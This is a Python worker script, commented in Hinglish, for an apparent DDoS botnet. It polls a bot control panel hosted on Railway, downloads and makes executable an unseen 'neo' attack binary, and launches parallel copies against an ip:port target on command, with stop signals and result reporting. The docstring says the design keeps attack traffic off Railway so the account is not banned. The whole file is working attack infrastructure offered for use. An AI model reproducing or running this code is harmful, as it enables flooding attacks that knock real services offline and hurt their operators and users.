#!/usr/bin/env python3
"""
worker.py — asli kaam yahi karta hai.

Bot Railway pe sirf control panel hota hai (koi attack traffic wahan se nahi jata,
isliye Railway account safe rehta hai). Ye worker apne machine (VPS / PC / Termux)
se bot ko poll karta hai, `neo` binary khud download karta hai aur attack chalata hai.

Zaroori env:
    WORKER_URL     https://<railway-domain>     (bot panel me dikhta hai)
    WORKER_TOKEN   bot panel me dikhta hai

Optional:
    WORKER_NAME    is worker ka naam (default: hostname)
    WORKERS        kitne parallel process (default 4)
    NEO_PATH       binary kahan save karna hai (default ./neo)
    POLL_INTERVAL  kitne sec me poll (default 2)

Chalane ka tarika:
    python3 worker.py
"""
import os
import sys
import time
import json
import hashlib
import platform
import subprocess
import urllib.request
import urllib.error
import urllib.parse
import signal

BASE = os.environ.get("WORKER_URL", "").strip().rstrip("/")
TOKEN = os.environ.get("WORKER_TOKEN", "").strip()
NAME = (os.environ.get("WORKER_NAME", "").strip() or platform.node() or "worker")[:32]
PARALLEL = max(1, min(32, int(os.environ.get("WORKERS", "4") or 4)))
POLL = max(0.5, float(os.environ.get("POLL_INTERVAL", "2") or 2))
NEO = os.environ.get("NEO_PATH", os.path.join(os.getcwd(), "neo"))
HOST = f"{platform.system()}-{platform.machine()}"

DEVNULL = subprocess.DEVNULL


def log(*a):
    print(time.strftime("%H:%M:%S"), *a, flush=True)


def http(path, payload=None, raw=False, timeout=25):
    url = BASE + path
    headers = {"X-Worker-Token": TOKEN, "User-Agent": "zaka-worker/2.0"}
    data = None
    if payload is not None:
        data = json.dumps(payload).encode()
        headers["Content-Type"] = "application/json"
    req = urllib.request.Request(url, data=data, headers=headers,
                                 method="POST" if payload is not None else "GET")
    with urllib.request.urlopen(req, timeout=timeout) as r:
        body = r.read()
    if raw:
        return body
    return json.loads(body.decode() or "{}")


def md5_file(path):
    try:
        h = hashlib.md5()
        with open(path, "rb") as f:
            for chunk in iter(lambda: f.read(65536), b""):
                h.update(chunk)
        return h.hexdigest()
    except Exception:
        return ""


def download_binary(info):
    log(f"⬇️  downloading neo ({info.get('size', 0) // 1024} KB)...")
    data = http("/api/binary", raw=True, timeout=180)
    tmp = NEO + ".part"
    with open(tmp, "wb") as f:
        f.write(data)
    os.replace(tmp, NEO)
    try:
        os.chmod(NEO, 0o755)
    except Exception:
        pass
    log(f"✅ neo ready ({len(data) // 1024} KB)")


def kill_procs(procs):
    for p in procs:
        try:
            if p.poll() is None:
                os.killpg(os.getpgid(p.pid), signal.SIGTERM)
        except Exception:
            try:
                p.terminate()
            except Exception:
                pass
    time.sleep(0.5)
    for p in procs:
        try:
            if p.poll() is None:
                os.killpg(os.getpgid(p.pid), signal.SIGKILL)
        except Exception:
            try:
                p.kill()
            except Exception:
                pass


def run_job(job, stop_id_holder):
    ip = str(job["ip"])
    port = str(job["port"])
    dur = max(1, int(job.get("duration", 10)))
    jid = job["id"]
    log(f"⚔️  job {jid} → {ip}:{port} for {dur}s x{PARALLEL}")

    procs = []
    for _ in range(PARALLEL):
        try:
            p = subprocess.Popen([NEO, ip, port, str(dur)],
                                 stdout=DEVNULL, stderr=DEVNULL, start_new_session=True)
            procs.append(p)
        except Exception as e:
            log("spawn fail:", e)

    if not procs:
        try:
            http("/api/result", {"job_id": jid, "worker": NAME, "status": "error",
                                 "detail": "binary spawn failed"})
        except Exception:
            pass
        return

    end = time.time() + dur
    stopped = False
    last_check = 0.0
    while time.time() < end:
        time.sleep(1)
        if all(p.poll() is not None for p in procs):
            break
        # stop signal check (har 2 sec)
        if time.time() - last_check >= 2:
            last_check = time.time()
            try:
                ping = http(f"/api/ping?name={urllib.parse.quote(NAME)}&host={HOST}", timeout=10)
                sid = str(ping.get("stop_id", "0"))
                if sid != stop_id_holder.get("last"):
                    stop_id_holder["last"] = sid
                    log("⛔ stop signal from bot")
                    stopped = True
                    break
            except Exception:
                pass

    kill_procs(procs)
    alive = sum(1 for p in procs if p.poll() is None)
    status = "stopped" if stopped else "done"
    log(f"{'⛔' if stopped else '✅'} job {jid} {status}")
    try:
        http("/api/result", {"job_id": jid, "worker": NAME, "status": status,
                             "detail": f"workers={len(procs)} alive={alive}"})
    except Exception as e:
        log("result post fail:", e)


def main():
    if not BASE:
        print("❌ WORKER_URL missing.  export WORKER_URL=\"https://xxx.up.railway.app\"")
        sys.exit(1)
    if not TOKEN:
        print("❌ WORKER_TOKEN missing. Bot me RUNNER panel se token lo.")
        sys.exit(1)

    log(f"👷 worker '{NAME}' → {BASE}  (parallel={PARALLEL}, host={HOST})")
    stop_holder = {"last": None}
    while True:
        try:
            ping = http(f"/api/ping?name={urllib.parse.quote(NAME)}&host={HOST}")
            if stop_holder["last"] is None:
                stop_holder["last"] = str(ping.get("stop_id", "0"))

            if ping.get("binary"):
                need = (not os.path.exists(NEO)) or os.path.getsize(NEO) != int(ping.get("size", 0))
                if not need and ping.get("md5") and md5_file(NEO) != ping.get("md5"):
                    need = True
                if need:
                    download_binary(ping)
            else:
                log("⏳ bot pe binary nahi hai — Owner Panel → 📤 Upload Binary")

            j = http(f"/api/job?name={urllib.parse.quote(NAME)}&host={HOST}")
            sid = str(j.get("stop_id", "0"))
            if stop_holder["last"] is not None and sid != stop_holder["last"]:
                stop_holder["last"] = sid
                log("⛔ stop signal (idle)")

            job = j.get("job")
            if job:
                if not (os.path.exists(NEO) and os.path.getsize(NEO) > 0):
                    log("⚠️ neo missing, job skip")
                    http("/api/result", {"job_id": job["id"], "worker": NAME,
                                         "status": "error", "detail": "neo missing"})
                else:
                    run_job(job, stop_holder)
                continue

            time.sleep(POLL)
        except KeyboardInterrupt:
            log("bye")
            break
        except urllib.error.HTTPError as e:
            log("http", e.code, "- token/url check karo")
            time.sleep(5)
        except Exception as e:
            log("err:", e)
            time.sleep(4)


if __name__ == "__main__":
    main()
